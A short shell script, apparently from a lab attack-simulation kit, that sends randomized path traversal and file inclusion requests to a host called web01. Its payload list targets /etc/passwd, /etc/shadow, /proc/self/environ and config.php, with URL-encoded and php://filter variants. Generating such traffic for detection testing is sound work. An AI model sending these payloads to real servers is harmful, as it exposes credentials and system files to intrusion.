#!/bin/sh
# Path traversal / file inclusion against web01 (T1190).
STEP_TOTAL=1; . /lab/attacks/lib.sh
use_ip
n=$(by_level 2 "$(rand 4 6)" "$(rand 10 14)")
step "Path traversal against web01 ($n requests)"
for i in $(seq "$n"); do
    page=$(pick 1 index.php view.php download.php page.php template.php)
    param=$(pick 1 page file path doc template)
    payload=$(pick 1 "../../../../etc/passwd" "....//....//....//etc/passwd" "..%2f..%2f..%2f..%2fetc%2fpasswd" \
        "php://filter/convert.base64-encode/resource=config.php" "/etc/shadow" "file:///etc/hosts" \
        "../../../../proc/self/environ" "..%252f..%252f..%252fetc%252fpasswd")
    hit "/$page?$param=$payload"
    nap
done
done_attack "path traversal finished"
